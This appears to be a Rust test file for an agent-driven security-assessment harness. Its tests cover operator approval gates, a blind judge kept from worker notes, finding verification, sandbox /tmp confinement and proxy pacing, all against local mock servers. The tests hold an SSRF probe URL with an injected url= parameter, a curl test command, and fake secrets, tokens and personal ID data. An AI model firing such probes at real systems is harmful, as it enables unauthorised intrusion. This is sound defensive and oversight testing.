                    search_calls: 1,
                    derived_allowed_urls: Vec::new(),
                }),
            })
            .unwrap();
    }

    let (tx, _) = broadcast::channel::<RuntimeEvent>(256);
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx)
        .unwrap()
        .with_approval_timeout(Duration::from_secs(5));

    // Fire two concurrent POST requests (`POST /api/a` and `POST /api/b`) that both hit Pending!
    let b1 = broker.clone();
    let u_a = format!("{origin}/api/a");
    let fut_a = tokio::spawn(async move {
        b1.http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: u_a,
                body: Some("{\"step\":1}".into()),
                intent_id: Some("int-100".into()),
                ..Default::default()
            },
        )
        .await
    });
    let b2 = broker.clone();
    let u_b = format!("{origin}/api/b");
    let fut_b = tokio::spawn(async move {
        b2.http_request(
            ActorRole::Worker,
            "worker-2",
            HttpProbeRequest {
                method: "POST".into(),
                url: u_b,
                body: Some("{\"step\":2}".into()),
                intent_id: Some("int-100".into()),
                ..Default::default()
            },
        )
        .await
    });

    // Wait until BOTH approval requests are parked in `ApprovalHub`.
    let wait_deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    let first_req_id = loop {
        let st = store.read_arc().unwrap();
        let pendings: Vec<String> = st
            .approvals
            .values()
            .filter(|r| r.status == holmes_kernel::ApprovalStatus::Pending)
            .map(|r| r.id.clone())
            .collect();
        if pendings.len() == 2 && broker.approvals().active_waiters() == 2 {
            break pendings[0].clone();
        }
        assert!(
            tokio::time::Instant::now() < wait_deadline,
            "timed out waiting for 2 concurrent pending approvals"
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    };

    // Operator resolves ONLY `first_req_id` with `ApprovedPattern("POST <origin>/*")` ->
    // `fut_b` is auto-drained and wakes immediately too!
    let rev = store.read_arc().unwrap().revision;
    broker
        .resolve_approval(
            rev,
            &first_req_id,
            ApprovalDecision::ApprovedPattern {
                pattern: format!("POST {origin}/*"),
            },
            Some("approve all POSTs on target".into()),
        )
        .unwrap();

    let resp_a = fut_a.await.unwrap().expect("POST /api/a must succeed");
    let resp_b = fut_b
        .await
        .unwrap()
        .expect("POST /api/b must auto-drain and succeed");
    assert_eq!(resp_a.status, 200);
    assert_eq!(resp_b.status, 200);
    assert_eq!(broker.approvals().active_waiters(), 0);
    assert_eq!(store.read_arc().unwrap().pending_approvals_count(), 0);
    let approvals_after_drain = store.read_arc().unwrap().approvals.len();
    assert_eq!(approvals_after_drain, 2);

    // Third `POST /api/c` executes automatically with ZERO new approval requests!
    let resp_c = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "POST".into(),
                url: format!("{origin}/api/c"),
                body: Some("{\"step\":3}".into()),
                intent_id: Some("int-100".into()),
                ..Default::default()
            },
        )
        .await
        .expect("POST /api/c must pass automatically via post_intel_approved_patterns");
    assert_eq!(resp_c.status, 200);
    assert_eq!(hits.load(std::sync::atomic::Ordering::SeqCst), 3);
    assert_eq!(
        store.read_arc().unwrap().approvals.len(),
        approvals_after_drain,
        "third POST must trigger 0 new approval requests"
    );

    // `DELETE /api/c` still requires approval!
    let broker_fast_timeout = broker
        .clone()
        .with_approval_timeout(Duration::from_millis(150));
    let del_err = broker_fast_timeout
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "DELETE".into(),
                url: format!("{origin}/api/c"),
                intent_id: Some("int-100".into()),
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
    assert!(
        matches!(del_err, RuntimeError::ApprovalTimedOut(_)),
        "DELETE must still require approval, got {del_err:?}"
    );

    srv.abort();
}

#[tokio::test]
async fn issue_100_blind_judge_needle_slicing_and_unconditional_supporting_wire_artifacts() {
    use crate::{BlindJudgeDecision, BlindJudgePacket, BlindJudgeVerdict, SemanticTruthJudge};
    use std::sync::Arc;

    // Build a 60 KB JS bundle where the secret key sits at byte offset ~56,000!
    let secret_needle = "sk_live_holmes100_deep_bundle_key_998877";
    let mut big_js = "/* bundle header */\n".to_string();
    while big_js.len() < 56_000 {
        big_js.push_str("const filler_variable_padding = '0123456789abcdef';\n");
    }
    big_js.push_str(&format!(
        "export const PROD_SECRET = \"{secret_needle}\";\n"
    ));
    while big_js.len() < 60_200 {
        big_js.push_str("const tail_padding = true;\n");
    }
    let big_js_srv = Arc::new(big_js);

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let origin = format!("http://127.0.0.1:{}", addr.port());
    let srv = tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            let js_body = Arc::clone(&big_js_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let first = req.lines().next().unwrap_or("");
                let (status, ctype, body): (&str, &str, &str) = if first
                    .starts_with("GET /static/app.js")
                {
                    ("200 OK", "application/javascript", js_body.as_str())
                } else if first.starts_with("GET /quiz/sources") {
                    (
                        "200 OK",
                        "application/json",
                        r#"{"sources":["internal-hr-bank","partner-pool"]}"#,
                    )
                } else if first.starts_with("GET /quiz/search") {
                    (
                        "200 OK",
                        "application/json",
                        r#"{"records":[{"name":"Alice Zhang","phone":"13800138000","id_card":"310101199001011234"}]}"#,
                    )
                } else if first.starts_with("GET /public") {
                    ("200 OK", "text/plain", "public-homepage-ok")
                } else {
                    ("404 Not Found", "text/plain", "not found")
                };
                let resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: {ctype}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
            });
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let broker = setup_broker(
        &temp.path().join("case-100-judge"),
        vec![TargetSpec::WebOrigin {
            origin: origin.clone(),
            notes: None,
        }],
        BoundaryPolicy::default(),
    );

    struct SpyJudge {
        packets: Arc<std::sync::Mutex<Vec<BlindJudgePacket>>>,
    }
    impl SemanticTruthJudge for SpyJudge {
        fn judge_model_label(&self) -> String {
            "spy-judge-100".into()
        }
        fn judge<'a>(
            &'a self,
            packet: &'a BlindJudgePacket,
        ) -> std::pin::Pin<
            Box<dyn std::future::Future<Output = crate::Result<BlindJudgeDecision>> + Send + 'a>,
        > {
            self.packets.lock().unwrap().push(packet.clone());
            Box::pin(async move {
                Ok(BlindJudgeDecision {
                    verdict: BlindJudgeVerdict::Verified,
                    reason: "Wire evidence confirmed".into(),
                    repair_hint: None,
                })
            })
        }
    }
    let captured_packets = Arc::new(std::sync::Mutex::new(Vec::new()));
    broker.set_semantic_judge(Some(Arc::new(SpyJudge {
        packets: Arc::clone(&captured_packets),
    })));

    // Part A: 60 KB JS bundle with needle at offset ~56,000 -> MATCH WINDOW includes key!
    let js_probe = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/static/app.js"),
                ..Default::default()
            },
        )
        .await
        .unwrap();

    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-100-big-js".into(),
                title: "Hardcoded production secret in app.js".into(),
                class: FindingClass::SensitiveDataExposure,
                severity_candidate: SeverityCandidate::High,
                cwe: Some("CWE-798".into()),
                target: format!("{origin}/static/app.js"),
                summary: "Prod key in bundle".into(),
                impact: "Credential compromise".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: Default::default(),
                artifact_hashes: [js_probe.artifact_hash].into(),
                verification: VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{origin}/static/app.js"),
                    headers: Default::default(),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some(secret_needle.into()),
                    expect_header_contains: None,
                    negative_control_url: Some(format!("{origin}/public")),
                    negative_control_method: None,
                    negative_control_headers: Default::default(),
                    negative_control_body: None,
                    negative_control_must_not_contain: Some(secret_needle.into()),
                    negative_control_must_not_contain_header: None,
                    object_id_location: None,
                    sentinel_object_id: None,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 1,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::SharedAsset,
                root_cause_key: None,
                appends_to: None,
                instances: Vec::new(),
                base_severity_candidate: None,
            },
        )
        .unwrap();

    let r1 = broker
        .run_verification("verifier-100", None, "f-100-big-js")
        .await
        .unwrap();
    assert_eq!(r1.outcome, VerificationOutcome::Verified);
    {
        let pkts = captured_packets.lock().unwrap();
        let pkt = pkts.last().unwrap();
        let sliced_body = pkt.tier1_wire_evidence[0]
            .pointer("/response/body")
            .and_then(|v| v.as_str())
            .unwrap();
        assert!(
            sliced_body.contains("[MATCH WINDOW @ byte offset"),
            "expected MATCH WINDOW annotation, got: {sliced_body}"
        );
        assert!(
            sliced_body.contains(secret_needle),
            "sliced body must preserve secret at offset ~56,000!"
        );
    }

    // Part B: `tier1_passed == true` on `/quiz/sources` + supporting wire capture `/quiz/search`
    // + self-authored plain-text note -> `original_wire_artifacts` includes `/quiz/search` and
    // strictly excludes the plain-text note!
    let sources_probe = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/quiz/sources"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    let search_pii_probe = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/quiz/search"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    let plain_note_meta = broker
        .fs_write(
            ActorRole::Worker,
            "worker-1",
            "notes/worker_claim.txt",
            b"WORKER NARRATIVE CLAIM SHOULD NEVER LEAK TO BLIND JUDGE",
        )
        .unwrap();

    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-100-quiz-pii".into(),
                title: "Unauthenticated Quiz PII leak".into(),
                class: FindingClass::SensitiveDataExposure,
                severity_candidate: SeverityCandidate::High,
                cwe: Some("CWE-284".into()),
                target: format!("{origin}/quiz/sources"),
                summary: "Unauth sources + search PII".into(),
                impact: "PII exposure".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: Default::default(),
                artifact_hashes: [
                    sources_probe.artifact_hash,
                    search_pii_probe.artifact_hash.clone(),
                    plain_note_meta.hash.clone(),
                ]
                .into(),
                verification: VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{origin}/quiz/sources"),
                    headers: Default::default(),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some("internal-hr-bank".into()),
                    expect_header_contains: None,
                    negative_control_url: Some(format!("{origin}/public")),
                    negative_control_method: None,
                    negative_control_headers: Default::default(),
                    negative_control_body: None,
                    negative_control_must_not_contain: Some("internal-hr-bank".into()),
                    negative_control_must_not_contain_header: None,
                    object_id_location: None,
                    sentinel_object_id: None,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 1,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::NamespacePolicy,
                root_cause_key: None,
                appends_to: None,
                instances: Vec::new(),
                base_severity_candidate: None,
            },
        )
        .unwrap();

    let r2 = broker
        .run_verification("verifier-100", None, "f-100-quiz-pii")
        .await
        .unwrap();
    assert_eq!(r2.outcome, VerificationOutcome::Verified);
    {
        let pkts = captured_packets.lock().unwrap();
        let pkt = pkts.last().unwrap();
        assert!(pkt.tier1_passed);
        assert!(
            !pkt.original_wire_artifacts.is_empty(),
            "original_wire_artifacts MUST be populated even when tier1_passed == true!"
        );
        let orig_json = serde_json::to_string(&pkt.original_wire_artifacts).unwrap();
        assert!(
            orig_json.contains(&search_pii_probe.artifact_hash)
                && orig_json.contains("310101199001011234"),
            "supporting /quiz/search PII wire capture must be visible to Blind Judge: {orig_json}"
        );
        assert!(
            !orig_json.contains(&plain_note_meta.hash)
                && !orig_json.contains("WORKER NARRATIVE CLAIM"),
            "plain-text Worker notes must NEVER be included in BlindJudgePacket!"
        );
    }

    srv.abort();
}

#[tokio::test]
async fn issue_100_spoofed_image_jpeg_ssrf_preserves_cleartext_and_verifies() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let origin = format!("http://127.0.0.1:{}", addr.port());
    let srv = tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let first = req.lines().next().unwrap_or("");
                if first.starts_with("GET /app.php/test/getimage") {
                    let body =
                        b"<!doctype html><title>Example Domain</title><body>SSRF Cleartext</body>";
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        body.len()
                    );
                    let _ = sock.write_all(hdr.as_bytes()).await;
                    let _ = sock.write_all(body).await;
                } else if first.starts_with("GET /real.jpg") {
                    let body: &[u8] = &[
                        0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, b'J', b'F', b'I', b'F', 0x00, 0x01,
                        0x89, 0xFE,
                    ];
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        body.len()
                    );
                    let _ = sock.write_all(hdr.as_bytes()).await;
                    let _ = sock.write_all(body).await;
                } else if first.starts_with("GET /public") {
                    let body = b"public-homepage-ok";
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        body.len()
                    );
                    let _ = sock.write_all(hdr.as_bytes()).await;
                    let _ = sock.write_all(body).await;
                } else {
                    let _ = sock
                        .write_all(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                        .await;
                }
            });
        }
    });

    // Direct unit checks on `detect_binary_response` magic-bytes-first contract.
    let mut jpeg_hdrs = BTreeMap::new();
    jpeg_hdrs.insert("content-type".into(), "image/jpeg".into());
    assert!(
        !crate::broker::detect_binary_response(
            &jpeg_hdrs,
            b"<!doctype html><title>Example Domain</title>"
        ),
        "UTF-8 HTML disguised under image/jpeg must detect as text (false)"
    );
    assert!(
        crate::broker::detect_binary_response(
            &jpeg_hdrs,
            &[0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, b'J', b'F', b'I', b'F']
        ),
        "Real JPEG magic bytes must detect as binary (true)"
    );
    let mut pdf_hdrs = BTreeMap::new();
    pdf_hdrs.insert("content-type".into(), "text/plain".into());
    assert!(
        crate::broker::detect_binary_response(&pdf_hdrs, b"%PDF-1.7\n1 0 obj\n<<>>\nendobj"),
        "PDF magic header must detect as binary even if Content-Type claims text/plain"
    );

    let temp = tempfile::tempdir().unwrap();
    let broker = setup_broker(
        &temp.path().join("case-100-ssrf"),
        vec![TargetSpec::WebOrigin {
            origin: origin.clone(),
            notes: None,
        }],
        BoundaryPolicy::default(),
    );

    let ssrf_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/app.php/test/getimage?url=https://example.com/a.jpg"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert!(!ssrf_resp.is_binary);
    assert!(ssrf_resp.body_preview.contains("Example Domain"));
    assert!(!ssrf_resp.body_preview.contains("[BINARY RESPONSE"));

    let real_jpg_resp = broker
        .http_request(
            ActorRole::Worker,
            "worker-1",
            HttpProbeRequest {
                method: "GET".into(),
                url: format!("{origin}/real.jpg"),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert!(real_jpg_resp.is_binary);
    assert!(real_jpg_resp.body_preview.contains("[BINARY RESPONSE"));

    broker
        .store()
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-100-ssrf-img".into(),
                title: "Unauthenticated SSRF in /app.php/test/getimage".into(),
                class: FindingClass::ServerSideRequestForgery,
                severity_candidate: SeverityCandidate::High,
                cwe: Some("CWE-918".into()),
                target: format!("{origin}/app.php/test/getimage"),
                summary: "Full response SSRF returning HTML under image/jpeg".into(),
                impact: "Internal network read".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: Default::default(),
                artifact_hashes: [ssrf_resp.artifact_hash].into(),
                verification: VerificationSpec::HttpReplay {
                    method: "GET".into(),
                    url: format!("{origin}/app.php/test/getimage?url=https://example.com/a.jpg"),
                    headers: Default::default(),
                    body: None,
                    expect_status: Some(200),
                    expect_body_contains: Some("Example Domain".into()),
                    expect_header_contains: None,
                    negative_control_url: Some(format!("{origin}/public")),
                    negative_control_method: None,
                    negative_control_headers: Default::default(),
                    negative_control_body: None,
                    negative_control_must_not_contain: Some("Example Domain".into()),
                    negative_control_must_not_contain_header: None,
                    object_id_location: None,
                    sentinel_object_id: None,
                },
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 1,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                instances: Vec::new(),
                base_severity_candidate: None,
            },
        )
        .unwrap();

    let receipt = broker
        .run_verification("verifier-100", None, "f-100-ssrf-img")
        .await
        .unwrap();
    assert_eq!(receipt.outcome, VerificationOutcome::Verified);

    srv.abort();
}

#[tokio::test]
async fn issue_101_slice1_broker_revision_watch_and_verify_singleflight_coalescing() {
    use std::sync::atomic::{AtomicUsize, Ordering};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let origin = format!("http://127.0.0.1:{port}");
    let replay_hits = Arc::new(AtomicUsize::new(0));
    let hits_srv = Arc::clone(&replay_hits);

    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = listener.accept().await else {
                break;
            };
            let hits = Arc::clone(&hits_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                if req.contains("GET /slow-vuln ") {
                    hits.fetch_add(1, Ordering::SeqCst);
                    tokio::time::sleep(Duration::from_millis(120)).await;
                    let body = r#"{"leak":"secret-101-token"}"#;
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = s.write_all(resp.as_bytes()).await;
                } else {
                    let body = r#"{"public":true}"#;
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = s.write_all(resp.as_bytes()).await;
                }
            });
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let store = CaseStore::new(dir.path().join("case-101-rt"));
    let (tx, _rx) = broadcast::channel(64);
    // Construct broker BEFORE opening the Case so `subscribe_revision` starts at 0!
    let broker = RuntimeBroker::new(store.clone(), ApprovalHub::new(), tx).unwrap();
    let mut rev_rx = broker.subscribe_revision();
    assert_eq!(*rev_rx.borrow(), 0);

    store
        .open_case(
            "case-101-rt",
            "Slice 1 singleflight & watch test",
            vec![TargetSpec::WebOrigin {
                origin: origin.clone(),
                notes: None,
            }],
            BoundaryPolicy::default(),
        )
        .unwrap();

    tokio::time::timeout(Duration::from_secs(2), rev_rx.changed())
        .await
        .expect("revision watch timed out")
        .unwrap();
    assert_eq!(*rev_rx.borrow(), 1);

    let art = store
        .store_artifact(
            ActorRole::Worker,
            "worker-1",
            "application/vnd.holmes.http+json",
            format!("GET {origin}/slow-vuln"),
            br#"{"status":200,"body":"secret-101-token"}"#,
        )
        .unwrap();
    assert_eq!(*rev_rx.borrow(), 2);

    let spec = VerificationSpec::HttpReplay {
        method: "GET".into(),
        url: format!("{origin}/slow-vuln"),
        headers: Default::default(),
        body: None,
        expect_status: Some(200),
        expect_body_contains: Some("secret-101-token".into()),
        expect_header_contains: None,
        negative_control_url: Some(format!("{origin}/public")),
        negative_control_method: None,
        negative_control_headers: Default::default(),
        negative_control_body: None,
        negative_control_must_not_contain: Some("secret-101-token".into()),
        negative_control_must_not_contain_header: None,
        object_id_location: None,
        sentinel_object_id: None,
    };
    store
        .propose_finding(
            ActorRole::Worker,
            "worker-1",
            Finding {
                id: "f-101-sf".into(),
                title: "Exposed secret endpoint".into(),
                class: holmes_kernel::FindingClass::SensitiveDataExposure,
                severity_candidate: holmes_kernel::SeverityCandidate::High,
                cwe: Some("CWE-200".into()),
                target: origin.clone(),
                summary: "Secret leaked".into(),
                impact: "Credential disclosure".into(),
                remediation: None,
                hypothesis_id: None,
                primitive_ids: Default::default(),
                artifact_hashes: [art.hash.clone()].into(),
                verification: spec,
                status: FindingStatus::Candidate,
                proposed_by: "worker-1".into(),
                proposed_at_revision: 2,
                verifications: Vec::new(),
                signoff: None,
                granularity: holmes_kernel::FindingGranularity::EndpointLogic,
                root_cause_key: None,
                appends_to: None,
                instances: Vec::new(),
                base_severity_candidate: None,
            },
        )
        .unwrap();

    // Two concurrent background verifiers must coalesce into ONE single replay!
    let b1 = broker.clone();
    let b2 = broker.clone();
    let (r1, r2) = tokio::join!(
        b1.run_background_verification("verifier-a", None, "f-101-sf"),
        b2.run_background_verification("verifier-b", None, "f-101-sf"),
    );
    let r1 = r1.unwrap();
    let r2 = r2.unwrap();
    assert_eq!(r1.outcome, VerificationOutcome::Verified);
    assert_eq!(
        r1.id, r2.id,
        "second concurrent verifier must coalesce onto first receipt"
    );
    assert_eq!(
        replay_hits.load(Ordering::SeqCst),
        1,
        "concurrent background verifications must send only 1 positive HTTP replay"
    );
    assert_eq!(
        store.read_arc().unwrap().findings["f-101-sf"]
            .verifications
            .len(),
        1
    );

    // Manual Operator `run_verification` on an idle finding MUST still re-execute!
    let r3 = broker
        .run_verification("operator-reverify", None, "f-101-sf")
        .await
        .unwrap();
    assert_eq!(r3.outcome, VerificationOutcome::Verified);
    assert_ne!(r3.id, r1.id);
    assert_eq!(replay_hits.load(Ordering::SeqCst), 2);
    assert_eq!(
        store.read_arc().unwrap().findings["f-101-sf"]
            .verifications
            .len(),
        2
    );

    srv.abort();
}

// ===========================================================================
// Holmes v4.1 Wave 2 TDD Unit Tests:
// 1. `LocalWorkspaceSandbox` `/tmp` & `/private/tmp` confinement + `EgressProxy` flood rate-gate
// 2. Passive `DomainFixtureBag` harvesting, `DELETE` tombstoning & Login `2xx` vault auto-persist
// 3. Test-role cross-write pre-authorization (`Risk Gate #1` Rule 6)
// 4. 0-Token `WireFootprintExtractor` (`CrossRoleReplay`, `FN1` symmetry, `setup_chain`, `error_oracles`, `validated_risk_coverages`)
// ===========================================================================

#[tokio::test]
async fn wave2_sandbox_tmp_confinement_and_proxy_flood_pacing_exempts_loopback() {
    use crate::{
        CommandSpec, DEFAULT_PROXY_MAX_RPS, LocalWorkspaceSandbox, compute_proxy_pacing_interval,
        is_loopback_proxy_host, rewrite_tmp_paths_for_workspace,
    };

    let temp = tempfile::tempdir().unwrap();
    let ws_dir = temp.path().join("workspace");
    let sandbox = LocalWorkspaceSandbox::new(&ws_dir);
    sandbox.prepare().unwrap();
    let ws_tmp = ws_dir.join("tmp");
    assert!(ws_tmp.is_dir(), "<workspace>/tmp must be pre-created");

    // 1. String rewriting: confines `/tmp/...` and `/private/tmp/...` while preserving URLs and `/tmp/holmes-*`.
    let rewritten = rewrite_tmp_paths_for_workspace(
        "cd /tmp && curl -s http://target.example/tmp/api -o /tmp/escape_test --dump=/private/tmp/hdrs --cdp=/tmp/holmes-cdp-99aa --rt=/private/tmp/holmes-runtime/browsers",
        &ws_dir,
    );
    let ws_tmp_str = ws_tmp.to_string_lossy();
    assert!(
        rewritten.contains(&format!("cd {ws_tmp_str} &&")),
        "bare /tmp must rewrite into <workspace>/tmp: {rewritten}"
    );
    assert!(
        rewritten.contains("http://target.example/tmp/api"),
        "URL path /tmp/api must NOT be mangled: {rewritten}"
    );
    assert!(
        rewritten.contains(&format!("-o {ws_tmp_str}/escape_test")),
        "/tmp/escape_test must rewrite into <workspace>/tmp/escape_test: {rewritten}"
    );
    assert!(
        rewritten.contains(&format!("--dump={ws_tmp_str}/hdrs")),
        "/private/tmp/hdrs must rewrite into <workspace>/tmp/hdrs: {rewritten}"
    );
    assert!(
        rewritten.contains("--cdp=/tmp/holmes-cdp-99aa")
            && rewritten.contains("--rt=/private/tmp/holmes-runtime/browsers"),
        "internal /tmp/holmes-* paths must stay untouched: {rewritten}"
    );

    // 2. Live child process execution verifies `/tmp/escape_test_*` never escapes to host `/tmp`
    //    and `TMPDIR`/`TMP`/`TEMP` all point inside `<workspace>/tmp`.
    let unique_file = format!(
        "escape_test_{}.txt",
        &uuid::Uuid::new_v4().simple().to_string()[..12]
    );
    let host_tmp_target = std::path::PathBuf::from("/tmp").join(&unique_file);
    let _ = fs::remove_file(&host_tmp_target);

    let mut attempt_override_env = BTreeMap::new();
    attempt_override_env.insert("TMPDIR".into(), "/tmp".into());
    attempt_override_env.insert("TMP".into(), "/tmp".into());
    attempt_override_env.insert("TEMP".into(), "/tmp".into());

    let out = sandbox
        .run(
            &CommandSpec {
                command: "sh".into(),
                args: vec![
                    "-c".into(),
                    format!(
                        "printf CONFINED_PAYLOAD > /tmp/{unique_file} && printf '%s|%s|%s|%s' \"$TMPDIR\" \"$TMP\" \"$TEMP\" /tmp/holmes-sock-keep"
                    ),
                ],
                cwd: None,
                env: attempt_override_env,
                stdin: None,
                timeout_secs: 10,
            },
            None,
            None,
        )
        .await
        .unwrap();
    assert_eq!(out.exit_code, Some(0));
    assert!(
        !host_tmp_target.exists(),
        "host /tmp/{unique_file} must NEVER be created!"
    );
    let jailed_target = ws_tmp.join(&unique_file);
    assert_eq!(
        fs::read_to_string(&jailed_target).unwrap(),
        "CONFINED_PAYLOAD"
    );
    let stdout_s = String::from_utf8_lossy(&out.stdout);
    let expected_env_line = format!("{ws_tmp_str}|{ws_tmp_str}|{ws_tmp_str}|/tmp/holmes-sock-keep");
    assert_eq!(stdout_s, expected_env_line);

    // 3. Outbound flood rate-gate exempts loopback hosts (0ms) and paces remote non-loopback origins.
    assert_eq!(DEFAULT_PROXY_MAX_RPS, 25);
    for lo in ["127.0.0.1", "localhost", "[::1]", "::1", "sub.localhost"] {
        assert!(is_loopback_proxy_host(lo), "{lo} must be loopback");
        assert_eq!(
            compute_proxy_pacing_interval(lo, None, Some(DEFAULT_PROXY_MAX_RPS)),
            None,
            "loopback host {lo} must have 0ms default flood pacing"
        );
        assert_eq!(
            compute_proxy_pacing_interval(lo, Some(0), Some(DEFAULT_PROXY_MAX_RPS)),
            None,
            "loopback host {lo} with rate_limit_ms=0 must have 0ms pacing"
        );
        assert_eq!(
            compute_proxy_pacing_interval(lo, Some(150), Some(DEFAULT_PROXY_MAX_RPS)),
            Some(Duration::from_millis(150)),
            "loopback host {lo} (e.g. SSH tunnel) MUST honor explicit operator rate_limit_ms=150"
        );
    }
    assert!(!is_loopback_proxy_host("fragile-appliance.corp.example"));
    assert_eq!(
        compute_proxy_pacing_interval(
            "fragile-appliance.corp.example",
            None,
            Some(DEFAULT_PROXY_MAX_RPS)
        ),
        Some(Duration::from_millis(40))
    );
    assert_eq!(
        compute_proxy_pacing_interval("fragile-appliance.corp.example", None, Some(100)),
        Some(Duration::from_millis(10))
    );
    assert_eq!(
        compute_proxy_pacing_interval("fragile-appliance.corp.example", Some(120), Some(25)),
        Some(Duration::from_millis(120))
    );
}

#[tokio::test]
async fn wave2_passive_fixture_harvesting_tombstoning_and_login_2xx_auto_persist() {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let srv = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = vec![0u8; 8192];
                let n = stream.read(&mut buf).await.unwrap_or(0);
                if n == 0 {
                    return;
                }
                let raw = String::from_utf8_lossy(&buf[..n]);
                let req_line = raw.lines().next().unwrap_or("");
                let mut parts = req_line.split_whitespace();
                let method = parts.next().unwrap_or("GET");
                let path = parts.next().unwrap_or("/");

                let (status, extra_hdrs, body) = match (method, path) {
                    ("GET", "/api/v1/orders") => (
                        "200 OK",
                        String::new(),
                        r#"{"code":200,"total":2000,"page":5,"internal_metadata":"http://10.20.30.40:8081/latest/meta","data":{"items":[{"id":"1001"},{"id":1002}]}}"#,
                    ),
                    ("GET", "/api/v1/orders/1001") => {
                        ("200 OK", String::new(), r#"{"id":"1001","amount":99}"#)
                    }
                    ("POST", "/api/v1/cart/lock") => (
                        "200 OK",
                        String::new(),
                        r#"{"checkout_id":"chk-9001","status":"locked"}"#,
                    ),
                    ("DELETE", "/api/v1/orders/1002") => ("204 No Content", String::new(), ""),
                    ("POST", "/api/v1/auth/login") => (
                        "200 OK",
                        concat!(
                            "Set-Cookie: csrftoken=csrf_noise_ignore; Path=/\r\n",
                            "Set-Cookie: session_id=sess_live_secret_554433; HttpOnly; Path=/\r\n"
                        )
                        .to_string(),
                        r#"{"code":0,"data":{"access_token":"jwt_live_token_secret_998877","username":"alice"}}"#,
                    ),
                    _ => ("404 Not Found", String::new(), r#"{"error":"not_found"}"#),
                };
                let resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: application/json\r\n{extra_hdrs}Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            });
        }
    });
